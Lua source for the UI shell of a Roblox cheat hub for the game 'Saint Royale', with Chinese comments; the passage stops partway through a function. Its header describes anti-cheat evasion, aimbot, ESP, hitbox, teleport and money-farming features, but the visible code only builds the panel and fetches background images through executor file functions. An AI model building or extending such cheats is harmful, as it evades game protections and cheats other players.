--[[
===========================================================================
  BCNK · 圣奥里  |  灵动岛控制台（功能版 · 全功能）
---------------------------------------------------------------------------
  UI 外壳：dynamic_island_ios.lua（d 开头 · iOS 灵动岛 / 加载卡 / 面板）
  功能逻辑：evrj_k6.lua（e 开头 · 过检测 + 全部功能）
---------------------------------------------------------------------------
  合并方式
    · 去掉 e 里的 WindUI 在线菜单库，界面整体改由灵动岛面板承载；
    · e 的过检测（远程脚本 / AD 拦截 / 被动嗅探 / 加固层）原样保留；
    · e 的全部功能函数、循环、回调原样保留，语义与 e 版本一一对应；
    · e 的菜单声明（Tab:Toggle / Slider / Dropdown / Button ...）通过
      一层 WindUI 兼容 shim 直接渲染成灵动岛面板里的控件，
      所以每个开关、滑块、下拉、按钮绑的都是 e 原本的回调。
---------------------------------------------------------------------------
  分区
    主功能      主页 / 刷钱 / 移动
    战斗与自瞄   战斗 / 自瞄 / Hitbox
    视觉        透视 ESP
    其他        医疗护送 / 传送与队伍 / 设置
    远程购买     黑市商店
---------------------------------------------------------------------------
  用法
    执行脚本 → 加载卡走完 → 点顶部胶囊（或长按）展开面板；
    面板可拖动标题栏移动，再点一次顶部灵动岛收面板；设置页里可绑定面板开关按键。
    全局对象：getgenv().DynamicIsland
===========================================================================
]]


-- ===========================================================================
--  一、灵动岛 UI 核心（d 的界面 + 面板渲染 + WindUI 兼容层）
-- ===========================================================================
--[[
============================================================================
  灵动岛 UI 核心（iOS Dynamic Island 风格 · 圣奥里 / Saint Royale）
  ---------------------------------------------------------------------------
  这一份是「壳」：胶囊 + 加载卡 + 面板 + 页面导航 + 控件渲染 + 通知。
  它本身不含任何游戏功能，只提供 IslandAPI：
      IslandAPI.WindUI            WindUI 兼容层（CreateWindow / Notify）
      IslandAPI.Notify(t, d)      弹一条灵动岛通知
      IslandAPI.SetStatus(text)   改面板底部状态文字
      IslandAPI.OpenPanel() / ClosePanel() / TogglePanel()
      IslandAPI.ShowLoader() / StartAutoLoad() / CloseLoader()
      IslandAPI.RenderSpec(spec)  按规格表批量建页（纯 UI 版用）
      IslandAPI.AddGroup / AddPage
      IslandAPI.Destroy()
============================================================================
]]

local IslandAPI = (function()

local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")

local LocalPlayer = Players.LocalPlayer
local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")

--==================== 外观常量 ====================
local S = {
	CompactSize = Vector2.new(190, 32),
	ExpandedSize = Vector2.new(300, 66),
	PanelW = 580,
	PanelH = 360,
	LoaderW = 420,
	LoaderH = 230,
	CornerRadius = 38,
	TopOffset = 10,

	IslandColor = Color3.new(0, 0, 0),
	PanelColor = Color3.fromRGB(16, 17, 22),
	RowColor = Color3.fromRGB(12, 13, 18),
	TextPrimary = Color3.fromRGB(245, 245, 247),
	TextSecondary = Color3.fromRGB(152, 152, 158),
	Accent = Color3.fromRGB(124, 58, 237),
	AccentBlue = Color3.fromRGB(37, 99, 235),
	Green = Color3.fromRGB(34, 197, 94),

	Ease = Enum.EasingStyle.Quint,
	Duration = 0.38,
}

local IMAGES = {
	Loader = "https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/1.jpg",
	PanelPool = {
		"https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/1.jpg",
		"https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/3.jpg",
		"https://raw.githubusercontent.com/951357nvjn/background/refs/heads/main/4.jpg",
	},
}

local FALLBACK_ASSET = "rbxassetid://10292092406"

--==================== 清理旧实例 ====================
for _, guiObj in ipairs(PlayerGui:GetChildren()) do
	if guiObj:IsA("ScreenGui") then
		local n = guiObj.Name
		if n == "DynamicIsland" or n == "IslandUI" or n == "DynamicIslandUI"
			or n == "BCNK_Island" or tostring(n):find("DynamicIsland") or tostring(n):find("IslandUI") then
			pcall(function() guiObj:Destroy() end)
		end
	end
end

--==================== 图片资源（下载失败回退内置） ====================
local function resolveImageAsset(url, key)
	local assetApi = getcustomasset or getsynasset
	if not (makefolder and writefile and assetApi) then
		return FALLBACK_ASSET
	end
	local dir = "BNCK"
	local path = dir .. "/" .. key .. ".png"

	local okFolder = pcall(function()
		if not isfolder(dir) then
			makefolder(dir)
		end
	end)
	if not okFolder then return FALLBACK_ASSET end

	if not isfile(path) then
		local okHttp, body = pcall(function() return game:HttpGet(url) end)
		if not okHttp or typeof(body) ~= "string" or #body < 100 then
			return FALLBACK_ASSET
		end
		if not pcall(writefile, path, body) then
			return FALLBACK_ASSET
		end
	end

	local okAsset, asset = pcall(assetApi, path)
	if okAsset and typeof(asset) == "string" and asset ~= "" then
		return asset
	end
	return FALLBACK_ASSET
end

--==================== 基础构造helper ====================
local function corner(parent, radius)
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(radius or 0, radius == nil and 0 or 10)
	c.Parent = parent
	return c
end

local function roundCorner(parent, px)
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, px or 10)
	c.Parent = parent
	return c
end

local function label(parent, opts)
	opts = opts or {}
	local l = Instance.new("TextLabel")
	l.BackgroundTransparency = 1
	l.Position = opts.pos or UDim2.new(0, 0, 0, 0)
	l.Size = opts.size or UDim2.new(1, 0, 1, 0)
	l.Font = opts.font or Enum.Font.Gotham
	l.TextSize = opts.textSize or 14
	l.TextColor3 = opts.color or S.TextPrimary
	l.TextXAlignment = opts.align or Enum.TextXAlignment.Left
	l.TextYAlignment = opts.valign or Enum.TextYAlignment.Center
	l.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
	l.TextStrokeTransparency = opts.stroke == nil and 0.55 or opts.stroke
	l.TextWrapped = opts.wrap or false
	l.RichText = false
	l.Text = opts.text or ""
	l.Parent = parent
	return l
end

--==================== Gui 骨架 ====================
local gui = Instance.new("ScreenGui")
gui.Name = "BCNK_Island"
gui.ResetOnSpawn = false
gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
gui.IgnoreGuiInset = true
gui.DisplayOrder = 999
gui.Parent = PlayerGui

--==================== 时钟胶囊 ====================
local island = Instance.new("Frame")
island.Name = "Island"
island.Visible = false
island.AnchorPoint = Vector2.new(0.5, 0)
island.Position = UDim2.new(0.5, 0, 0, S.TopOffset)
island.Size = UDim2.new(0, S.CompactSize.X, 0, S.CompactSize.Y)
island.BackgroundColor3 = S.IslandColor
island.BorderSizePixel = 0
island.ClipsDescendants = true
island.Active = false
island.ZIndex = 10
island.Parent = gui
roundCorner(island, S.CornerRadius)

local islandScale = Instance.new("UIScale")
islandScale.Scale = 1
islandScale.Parent = island

local leading = Instance.new("Frame")
leading.Name = "Leading"
leading.BackgroundTransparency = 1
leading.AnchorPoint = Vector2.new(0, 0.5)
leading.Position = UDim2.new(0, 14, 0.5, 0)
leading.Size = UDim2.new(0, 70, 0, 22)
leading.Parent = island

local leadingTitle = label(leading, {
	text = "00:00",
	font = Enum.Font.GothamSemibold,
	textSize = 13,
})

local camera = Instance.new("Frame")
camera.Name = "Camera"
camera.AnchorPoint = Vector2.new(0.5, 0.5)
camera.Position = UDim2.new(0.5, 0, 0.5, 0)
camera.Size = UDim2.new(0, 58, 0, 18)
camera.BackgroundColor3 = Color3.fromRGB(28, 8, 20)
camera.BorderSizePixel = 0
camera.Parent = island
Instance.new("UICorner", camera).CornerRadius = UDim.new(1, 0)

local lens = Instance.new("Frame")
lens.AnchorPoint = Vector2.new(1, 0.5)
lens.Position = UDim2.new(1, -10, 0.5, 0)
lens.Size = UDim2.new(0, 10, 0, 10)
lens.BackgroundColor3 = Color3.fromRGB(16, 22, 34)
lens.BorderSizePixel = 0
lens.Parent = camera
Instance.new("UICorner", lens).CornerRadius = UDim.new(1, 0)

local lensGlint = Instance.new("Frame")
lensGlint.AnchorPoint = Vector2.new(0.35, 0.3)
lensGlint.Size = UDim2.new(0, 2, 0, 2)
lensGlint.BackgroundColor3 = Color3.fromRGB(112, 154, 214)
lensGlint.BorderSizePixel = 0
lensGlint.Parent = lens

local trailing = Instance.new("Frame")
trailing.Name = "Trailing"
trailing.BackgroundTransparency = 1
trailing.AnchorPoint = Vector2.new(1, 0.5)
trailing.Position = UDim2.new(1, -14, 0.5, 0)
trailing.Size = UDim2.new(0, 58, 0, 22)
trailing.Parent = island

local trailingTitle = label(trailing, {
	text = "BCNK",
	font = Enum.Font.GothamBold,
	textSize = 14,
	align = Enum.TextXAlignment.Right,
})

local expandedRoot = Instance.new("Frame")
expandedRoot.Name = "Expanded"
expandedRoot.BackgroundTransparency = 1
expandedRoot.Position = UDim2.new(0, 22, 0, 18)
expandedRoot.Size = UDim2.new(1, -44, 1, -36)
expandedRoot.Visible = false
expandedRoot.Parent = island

local expTitle = label(expandedRoot, {
	text = "BCNK",
	font = Enum.Font.GothamSemibold,
	textSize = 16,
	size = UDim2.new(1, 0, 0, 22),
})

local expSubtitle = label(expandedRoot, {
	text = "",
	font = Enum.Font.Gotham,
	textSize = 13,
	color = S.TextSecondary,
	size = UDim2.new(1, 0, 0, 18),
	pos = UDim2.new(0, 0, 0, 28),
})

--==================== 加载卡 ====================
local loader = Instance.new("Frame")
loader.Name = "Loader"
loader.AnchorPoint = Vector2.new(0.5, 0.5)
loader.Position = UDim2.new(0.5, 0, 0.5, 0)
loader.Size = UDim2.new(0, S.LoaderW, 0, S.LoaderH)
loader.BackgroundColor3 = S.PanelColor
loader.BackgroundTransparency = 1
loader.ClipsDescendants = true
loader.Visible = false
loader.Parent = gui
roundCorner(loader, 26)

local loaderScale = Instance.new("UIScale")
loaderScale.Scale = 1
loaderScale.Parent = loader

local loaderBg = Instance.new("ImageLabel")
loaderBg.Name = "Background"
loaderBg.Size = UDim2.new(1, 0, 1, 0)
loaderBg.BackgroundTransparency = 1
loaderBg.Image = resolveImageAsset(IMAGES.Loader, "loader")
loaderBg.ScaleType = Enum.ScaleType.Crop
loaderBg.ZIndex = 0
loaderBg.Parent = loader
roundCorner(loaderBg, 26)

local loaderShade = Instance.new("Frame")
loaderShade.Size = UDim2.new(1, 0, 1, 0)
loaderShade.BackgroundColor3 = Color3.fromRGB(8, 9, 13)
loaderShade.BackgroundTransparency = 0.55
loaderShade.BorderSizePixel = 0
loaderShade.ZIndex = 1
loaderShade.Parent = loader
roundCorner(loaderShade, 26)

local loaderStroke = Instance.new("UIStroke")
loaderStroke.Color = Color3.fromRGB(48, 49, 58)
loaderStroke.Thickness = 0
loaderStroke.Transparency = 1
loaderStroke.Parent = loader

local loaderTitle = label(loader, {
	text = "BCNK HUB",
	font = Enum.Font.GothamBold,
	textSize = 24,
	size = UDim2.new(1, -56, 0, 30),
	pos = UDim2.new(0, 28, 0, 26),
	stroke = 1,
})

local loaderSubtitle = label(loader, {
	text = "圣奥里 · 灵动岛",
	font = Enum.Font.Gotham,
	textSize = 13,
	color = S.TextSecondary,
	size = UDim2.new(1, -56, 0, 18),
	pos = UDim2.new(0, 28, 0, 60),
	stroke = 1,
})

local loaderStatus = label(loader, {
	text = "正在加载...",
	font = Enum.Font.GothamMedium,
	textSize = 14,
	size = UDim2.new(1, -100, 0, 18),
	pos = UDim2.new(0, 28, 0, 112),
	stroke = 1,
})

local loaderPercent = label(loader, {
	text = "0%",
	font = Enum.Font.GothamBold,
	textSize = 15,
	align = Enum.TextXAlignment.Right,
	size = UDim2.new(0, 60, 0, 18),
	pos = UDim2.new(1, -88, 0, 112),
	stroke = 1,
})

local loaderTrack = Instance.new("Frame")
loaderTrack.Position = UDim2.new(0, 28, 0, 148)
loaderTrack.Size = UDim2.new(1, -56, 0, 6)
loaderTrack.BackgroundColor3 = Color3.fromRGB(38, 38, 44)
loaderTrack.BorderSizePixel = 0
loaderTrack.ClipsDescendants = true
loaderTrack.Parent = loader
Instance.new("UICorner", loaderTrack).CornerRadius = UDim.new(1, 0)

local loaderFill = Instance.new("Frame")
loaderFill.Size = UDim2.new(0, 0, 1, 0)
loaderFill.BackgroundColor3 = S.Accent
loaderFill.BorderSizePixel = 0
loaderFill.Parent = loaderTrack
Instance.new("UICorner", loaderFill).CornerRadius = UDim.new(1, 0)

local loaderShine = Instance.new("Frame")
loaderShine.AnchorPoint = Vector2.new(0, 0.5)
loaderShine.Position = UDim2.new(0, -90, 0.5, 0)
loaderShine.Size = UDim2.new(0, 90, 1, 0)
loaderShine.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
loaderShine.BackgroundTransparency = 0.78
loaderShine.BorderSizePixel = 0
loaderShine.ZIndex = 3
loaderShine.Parent = loaderTrack
Instance.new("UICorner", loaderShine).CornerRadius = UDim.new(1, 0)

local loaderFooter = label(loader, {
	text = "等待服务端响应",
	font = Enum.Font.Gotham,
	textSize = 12,
	color = S.TextSecondary,
	size = UDim2.new(1, -56, 0, 16),
	pos = UDim2.new(0, 28, 0, 176),
	stroke = 1,
})

local titleLine = Instance.new("Frame")
titleLine.Position = UDim2.new(0, 28, 0, 18)
titleLine.Size = UDim2.new(1, -56, 0, 2)
titleLine.BackgroundColor3 = S.AccentBlue
titleLine.BorderSizePixel = 0
titleLine.ZIndex = 2
titleLine.Parent = loader
Instance.new("UICorner", titleLine).CornerRadius = UDim.new(1, 0)

--==================== 主面板 ====================
local panel = Instance.new("Frame")
panel.Name = "FeaturePanel"
panel.AnchorPoint = Vector2.new(0.5, 0.5)
panel.Position = UDim2.new(0.5, 0, 0.5, 0)
panel.Size = UDim2.new(0, S.PanelW, 0, S.PanelH)
panel.BackgroundColor3 = Color3.fromRGB(18, 19, 24)
panel.BackgroundTransparency = 1
panel.ClipsDescendants = true
panel.Active = false
panel.Visible = false
panel.Parent = gui
local PANEL_RADIUS = 24            -- 展开后四角的圆角
local PANEL_RADIUS_PILL = 44       -- 收在胶囊里时的圆角（药丸形）
local panelCorner = roundCorner(panel, PANEL_RADIUS)

-- 面板描边：展开时才淡入，让四角更"干净"
local panelStroke = Instance.new("UIStroke")
panelStroke.Color = Color3.fromRGB(255, 255, 255)
panelStroke.Thickness = 1
panelStroke.Transparency = 0.88
panelStroke.Parent = panel

local panelScale = Instance.new("UIScale")
panelScale.Scale = 1
panelScale.Parent = panel

-- 内容层：透明容器，方便整体位移 + 统一淡入淡出（内容圆角跟着父面板裁）
local panelSurface = Instance.new("Frame")
panelSurface.Name = "Surface"
panelSurface.BackgroundTransparency = 1
panelSurface.BorderSizePixel = 0
panelSurface.Size = UDim2.new(1, 0, 1, 0)
panelSurface.Position = UDim2.new(0, 0, 0, 0)
panelSurface.ClipsDescendants = true
panelSurface.Active = false
panelSurface.ZIndex = 2
panelSurface.Parent = panel
local surfaceCorner = roundCorner(panelSurface, PANEL_RADIUS)

local panelBg = Instance.new("ImageLabel")
panelBg.Name = "Background"
panelBg.Size = UDim2.new(1, 0, 1, 0)
panelBg.BackgroundTransparency = 1
panelBg.Image = resolveImageAsset(IMAGES.PanelPool[1], "panel_1")
panelBg.ScaleType = Enum.ScaleType.Crop
panelBg.ZIndex = 0
panelBg.Parent = panelSurface
roundCorner(panelBg, PANEL_RADIUS)

local panelShade = Instance.new("Frame")
panelShade.Size = UDim2.new(1, 0, 1, 0)
panelShade.BackgroundColor3 = Color3.fromRGB(9, 10, 14)
panelShade.BackgroundTransparency = 0.35
panelShade.BorderSizePixel = 0
panelShade.ZIndex = 1
panelShade.Parent = panelSurface
roundCorner(panelShade, PANEL_RADIUS)

-- 标题栏
local panelHeader = Instance.new("Frame")
panelHeader.Name = "Header"
panelHeader.BackgroundTransparency = 1
panelHeader.Position = UDim2.new(0, 18, 0, 12)
panelHeader.Size = UDim2.new(1, -36, 0, 32)
panelHeader.ZIndex = 5
panelHeader.Parent = panelSurface

local panelTitle = label(panelHeader, {
	text = "BCNK",
	font = Enum.Font.GothamBold,
	textSize = 20,
	align = Enum.TextXAlignment.Left,
})

local panelSub = label(panelHeader, {
	text = "圣奥里 · 灵动岛",
	font = Enum.Font.Gotham,
	textSize = 13,
	color = S.TextSecondary,
	align = Enum.TextXAlignment.Right,
})

-- 左侧导航
local nav = Instance.new("ScrollingFrame")
nav.Name = "Nav"
nav.BackgroundColor3 = Color3.fromRGB(20, 21, 28)
nav.BackgroundTransparency = 0.35
nav.BorderSizePixel = 0
nav.Position = UDim2.new(0, 14, 0, 52)
nav.Size = UDim2.new(0, 132, 0, S.PanelH - 52 - 46)
nav.CanvasSize = UDim2.new(0, 0, 0, 0)
nav.ScrollBarThickness = 2
nav.ScrollBarImageColor3 = S.Accent
nav.ClipsDescendants = true
nav.Active = false
nav.ZIndex = 5
nav.Parent = panelSurface
roundCorner(nav, 14)

-- 内容区
local content = Instance.new("Frame")
content.Name = "Content"
content.BackgroundTransparency = 1
content.Position = UDim2.new(0, 152, 0, 52)
content.Size = UDim2.new(1, -166, 0, S.PanelH - 52 - 46)
content.ClipsDescendants = true
content.Active = false
content.ZIndex = 5
content.Parent = panelSurface
roundCorner(content, 10)

-- 页签行（当前分组下的页面）
local chipsRow = Instance.new("ScrollingFrame")
chipsRow.Name = "Chips"
chipsRow.BackgroundTransparency = 1
chipsRow.BorderSizePixel = 0
chipsRow.Position = UDim2.new(0, 0, 0, 0)
chipsRow.Size = UDim2.new(1, 0, 0, 34)
chipsRow.CanvasSize = UDim2.new(0, 0, 0, 0)
chipsRow.ScrollBarThickness = 0
chipsRow.ScrollingDirection = Enum.ScrollingDirection.X
chipsRow.ClipsDescendants = true
chipsRow.ZIndex = 5
chipsRow.Parent = content

local pagesHost = Instance.new("Frame")
pagesHost.Name = "Pages"
pagesHost.BackgroundTransparency = 1
pagesHost.Position = UDim2.new(0, 0, 0, 38)
pagesHost.Size = UDim2.new(1, 0, 1, -38)
pagesHost.ClipsDescendants = true
pagesHost.ZIndex = 5
pagesHost.Parent = content
roundCorner(pagesHost, 10)

-- 底部信息
local panelFooter = Instance.new("Frame")
panelFooter.Name = "Footer"
panelFooter.BackgroundTransparency = 1
panelFooter.Position = UDim2.new(0, 14, 1, -36)
panelFooter.Size = UDim2.new(1, -28, 0, 30)
panelFooter.Active = false
panelFooter.ZIndex = 5
panelFooter.Parent = panelSurface

local footerAvatar = Instance.new("ImageLabel")
footerAvatar.Size = UDim2.new(0, 26, 0, 26)
footerAvatar.BackgroundColor3 = Color3.fromRGB(30, 32, 40)
footerAvatar.BorderSizePixel = 0
footerAvatar.Image = ("rbxthumb://type=AvatarHeadShot&id=%d&w=150&h=150"):format(LocalPlayer.UserId)
footerAvatar.ScaleType = Enum.ScaleType.Crop
footerAvatar.Parent = panelFooter
Instance.new("UICorner", footerAvatar).CornerRadius = UDim.new(1, 0)

local footerName = label(panelFooter, {
	text = LocalPlayer.Name,
	font = Enum.Font.GothamSemibold,
	textSize = 13,
	size = UDim2.new(0, 170, 1, 0),
	pos = UDim2.new(0, 34, 0, 0),
})

task.spawn(function()
	local ok, thumbnail = pcall(function()
		return Players:GetUserThumbnailAsync(
			LocalPlayer.UserId,
			Enum.ThumbnailType.HeadShot,
			Enum.ThumbnailSize.Size150x150
		)
	end)
	if ok and typeof(thumbnail) == "string" and thumbnail ~= "" then
		footerAvatar.Image = thumbnail
	end
end)

--==================== 轻提示（Toast） ====================
local toast = Instance.new("Frame")
toast.Name = "Toast"
toast.AnchorPoint = Vector2.new(0.5, 0)
toast.Position = UDim2.new(0.5, 0, 0, 58)
toast.Size = UDim2.new(0, 300, 0, 46)
toast.BackgroundColor3 = Color3.fromRGB(16, 17, 22)
toast.BackgroundTransparency = 1
toast.BorderSizePixel = 0
toast.Visible = false
toast.ZIndex = 20
toast.Parent = gui
roundCorner(toast, 14)

local toastStroke = Instance.new("UIStroke")
toastStroke.Color = Color3.fromRGB(58, 60, 70)
toastStroke.Transparency = 1
toastStroke.Parent = toast

local toastTitle = label(toast, {
	text = "",
	font = Enum.Font.GothamSemibold,
	textSize = 13,
	size = UDim2.new(1, -24, 0, 20),
	pos = UDim2.new(0, 12, 0, 6),
})

local toastDesc = label(toast, {
	text = "",
	font = Enum.Font.Gotham,
	textSize = 12,
	color = S.TextSecondary,
	size = UDim2.new(1, -24, 0, 16),
	pos = UDim2.new(0, 12, 0, 24),
})

local toastQueue = {}
local toastBusy = false
local tweenStrokeOut

local function runToastQueue()
	if toastBusy then return end
	toastBusy = true
	task.spawn(function()
		while #toastQueue > 0 do
			local item = table.remove(toastQueue, 1)
			toastTitle.Text = item[1] or ""
			toastDesc.Text = item[2] or ""
			toast.Visible = true
			toast.BackgroundTransparency = 1
			toastStroke.Transparency = 1
			TweenService:Create(toast, TweenInfo.new(0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
				BackgroundTransparency = 0.05,
			}):Play()
			TweenService:Create(toastStroke, TweenInfo.new(0.18), { Transparency = 0.35 }):Play()
			task.wait(item[3] or 2.2)
			TweenService:Create(toast, TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
				BackgroundTransparency = 1,
			}):Play()
			tweenStrokeOut()
			task.wait(0.2)
			toast.Visible = false
		end
		toastBusy = false
	end)
end

tweenStrokeOut = function()
	TweenService:Create(toastStroke, TweenInfo.new(0.2), { Transparency = 1 }):Play()
end

local quiet = false

local function Notify(title, desc, duration)
	if quiet then return end
	table.insert(toastQueue, { tostring(title or "BCNK"), tostring(desc or ""), duration })
	runToastQueue()
end

--==================== 面板开合 / 胶囊交互 ====================
local state = {
	expanded = false,
	panelOpen = false,
	loading = false,
	progressReady = false,
	featuresReady = false,
	loaderClosing = false,
	overloadToken = 0,
	loadHeartbeat = nil,
	pressing = false,
}

local function animateSize(target)
	TweenService:Create(
		island,
		TweenInfo.new(S.Duration, S.Ease, Enum.EasingDirection.Out),
		{ Size = UDim2.new(0, target.X, 0, target.Y) }
	):Play()
end

local function showExpanded(visible)
	expandedRoot.Visible = visible
	leading.Visible = not visible
	trailing.Visible = not visible
	camera.Visible = not visible
end

local function expand(message, sub)
	if state.expanded then
		if message then expTitle.Text = tostring(message) end
		if sub then expSubtitle.Text = tostring(sub) end
		return
	end
	state.expanded = true
	if message then expTitle.Text = tostring(message) end
	expSubtitle.Text = sub ~= nil and tostring(sub) or ""
	showExpanded(true)
	animateSize(S.ExpandedSize)
end

local function collapse()
	if not state.expanded then return end
	state.expanded = false
	showExpanded(false)
	animateSize(S.CompactSize)
end

--==================== 胶囊 -> 功能面板 的丝滑展开 ====================
-- 思路：面板从胶囊所在的矩形"长"到屏幕中央，尺寸 / 位置 / 圆角 / 底色 同步补间；
-- 内容层延迟一点再整块淡入并轻微上浮，收起来时反向播放。
local PANEL_BG_COLOR = Color3.fromRGB(18, 19, 24)
local PANEL_OPEN_TIME = 0.42
local PANEL_CLOSE_TIME = 0.26
local panelHomePos = UDim2.new(0.5, 0, 0.44, 0)
local panelMoved = false
local panelTweens = {}
local panelAnimToken = 0
local panelSettled = false   -- 是否已经完整展开（用于快速开合时的无缝接力）

local function trackTween(tw)
	panelTweens[#panelTweens + 1] = tw
	return tw
end

local function clearPanelTweens()
	for i = #panelTweens, 1, -1 do
		pcall(function() panelTweens[i]:Cancel() end)
		panelTweens[i] = nil
	end
end

-- 胶囊当前的屏幕矩形 -> 面板起始的 Position / Size（抵消面板 UIScale）
local function capsuleRect()
	local cam = workspace.CurrentCamera
	local vp = (cam and cam.ViewportSize) or gui.AbsoluteSize
	local ap, as = island.AbsolutePosition, island.AbsoluteSize
	local scale = panelScale.Scale > 0 and panelScale.Scale or 1
	local w = math.max(as.X / scale, 1)
	local h = math.max(as.Y / scale, 1)
	local cx = ap.X + as.X * 0.5
	local cy = ap.Y + as.Y * 0.5
	return UDim2.new(0.5, cx - vp.X * 0.5, 0.5, cy - vp.Y * 0.5), UDim2.new(0, w, 0, h)
end

-- 胶囊里的文字/摄像头随展开一起淡掉，收起时淡回来，避免"闪一下"
local islandFadeList = nil
local islandAlpha = Instance.new("NumberValue")
islandAlpha.Value = 1

local function collectTransparency(root, includeRoot)
	local list = {}
	local function push(obj)
		local rec
		if obj:IsA("UIStroke") then
			rec = { inst = obj, bg = obj.Transparency }
		elseif obj:IsA("TextLabel") or obj:IsA("TextButton") or obj:IsA("TextBox") then
			rec = { inst = obj, bg = obj.BackgroundTransparency, tx = obj.TextTransparency, st = obj.TextStrokeTransparency }
		elseif obj:IsA("ImageLabel") or obj:IsA("ImageButton") then
			rec = { inst = obj, bg = obj.BackgroundTransparency, im = obj.ImageTransparency }
		elseif obj:IsA("GuiObject") then
			rec = { inst = obj, bg = obj.BackgroundTransparency }
		end
		if rec then list[#list + 1] = rec end
	end
	if includeRoot then push(root) end
	for _, d in ipairs(root:GetDescendants()) do
		if d:IsA("GuiObject") or d:IsA("UIStroke") then push(d) end
	end
	return list
end

local function applyAlpha(list, alpha)
	if not list then return end
	alpha = math.clamp(alpha or 1, 0, 1)
	local hide = 1 - alpha
	for i = 1, #list do
		local r = list[i]
		local o = r.inst
		if r.bg then o.BackgroundTransparency = r.bg + (1 - r.bg) * hide end
		if r.tx then o.TextTransparency = r.tx + (1 - r.tx) * hide end
		if r.st then o.TextStrokeTransparency = r.st + (1 - r.st) * hide end
		if r.im then o.ImageTransparency = r.im + (1 - r.im) * hide end
	end
end

islandAlpha.Changed:Connect(function(v)
	applyAlpha(islandFadeList, v)
end)

local function fadeIsland(toAlpha, duration, delay)
	islandFadeList = islandFadeList or collectTransparency(island, false)
	trackTween(TweenService:Create(
		islandAlpha,
		TweenInfo.new(duration, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, 0, false, delay or 0),
		{ Value = toAlpha }
	)):Play()
end

-- 内容层淡入淡出：用一枚 NumberValue 当驱动，逐帧同步所有控件的透明度
local panelFadeList = nil
local surfaceAlpha = Instance.new("NumberValue")
surfaceAlpha.Value = 1

surfaceAlpha.Changed:Connect(function(v)
	applyAlpha(panelFadeList, v)
end)

-- 圆角驱动：用数值补间同步写两个 UICorner，任何客户端都能跑
local radiusDriver = Instance.new("NumberValue")
radiusDriver.Value = PANEL_RADIUS
radiusDriver.Changed:Connect(function(v)
	panelCorner.CornerRadius = UDim.new(0, v)
	surfaceCorner.CornerRadius = UDim.new(0, v)
end)

local function tweenRadius(toValue, duration, style, dir)
	trackTween(TweenService:Create(
		radiusDriver,
		TweenInfo.new(duration, style, dir),
		{ Value = toValue }
	)):Play()
end

local surfaceTween = nil

local function setSurfaceAlphaInstant(a)
	if surfaceTween then
		pcall(function() surfaceTween:Cancel() end)
		surfaceTween = nil
	end
	if not panelFadeList then return end
	surfaceAlpha.Value = a
	applyAlpha(panelFadeList, a)
end

local function fadeSurface(toAlpha, duration, delay)
	if surfaceTween then
		pcall(function() surfaceTween:Cancel() end)
	end
	surfaceTween = trackTween(TweenService:Create(
		surfaceAlpha,
		TweenInfo.new(duration, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, 0, false, delay or 0),
		{ Value = toAlpha }
	))
	surfaceTween:Play()
end

local rebuildNav
local navDirty = false
local paintNav
local renderChips

local function openPanel()
	if state.loading or loader.Visible or not island.Visible then return end
	if navDirty then rebuildNav() end
	if state.panelOpen then return end
	state.panelOpen = true
	collapse()
	clearPanelTweens()
	panelAnimToken = panelAnimToken + 1

	-- 若上一次收起还没播完就又点开，就从当前所在的形态接着长，不跳变
	local resuming = panel.Visible and not panelSettled
	local startPos, startSize = capsuleRect()
	if resuming then
		startPos, startSize = panel.Position, panel.Size
	end

	panel.AnchorPoint = Vector2.new(0.5, 0.5)
	panel.Position = startPos
	panel.Size = startSize
	panel.Visible = true
	if not resuming then
		panel.BackgroundColor3 = S.IslandColor
		radiusDriver.Value = PANEL_RADIUS_PILL -- 收成药丸形，从胶囊那儿接着长
		panelSurface.Position = UDim2.new(0, 0, 0, 10)
		if panelFadeList then applyAlpha(panelFadeList, 1) end
		panelFadeList = collectTransparency(panelSurface, false)
		setSurfaceAlphaInstant(0)
		panelStroke.Transparency = 1
	elseif not panelFadeList then
		panelFadeList = collectTransparency(panelSurface, false)
	end
	panel.BackgroundTransparency = 0

	-- 1) 壳体：从胶囊矩形长到面板矩形，圆角同步从药丸形收到圆角矩形
	local openTween = trackTween(TweenService:Create(
		panel,
		TweenInfo.new(PANEL_OPEN_TIME, Enum.EasingStyle.Quint, Enum.EasingDirection.Out),
		{
			Position = panelHomePos,
			Size = UDim2.new(0, S.PanelW, 0, S.PanelH),
			BackgroundColor3 = PANEL_BG_COLOR,
		}
	))
	openTween.Completed:Connect(function()
		if state.panelOpen then panelSettled = true end
	end)
	openTween:Play()

	tweenRadius(PANEL_RADIUS, PANEL_OPEN_TIME, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)

	trackTween(TweenService:Create(
		panelSurface,
		TweenInfo.new(0.36, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, 0, false, 0.04),
		{ Position = UDim2.new(0, 0, 0, 0) }
	)):Play()

	-- 2) 内容：略晚一点整块淡入，配合上浮，看起来更顺
	fadeSurface(1, 0.30, 0.10)
	trackTween(TweenService:Create(
		panelStroke,
		TweenInfo.new(0.34, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, 0, false, 0.10),
		{ Transparency = 0.88 }
	)):Play()
end

local function closePanel()
	if not state.panelOpen then return end
	state.panelOpen = false
	clearPanelTweens()
	local wasSettled = panelSettled
	panelSettled = false
	panelAnimToken = panelAnimToken + 1
	local token = panelAnimToken

	if wasSettled then
		panelHomePos = panel.Position  -- 记住拖动后的位置，下次还开在这里
	end
	local startPos, startSize = capsuleRect()

	local morph = trackTween(TweenService:Create(
		panel,
		TweenInfo.new(PANEL_CLOSE_TIME, Enum.EasingStyle.Quint, Enum.EasingDirection.In),
		{
			Position = startPos,
			Size = startSize,
			BackgroundColor3 = S.IslandColor,
		}
	))
	morph.Completed:Connect(function()
		if token ~= panelAnimToken then return end
		panel.Visible = false
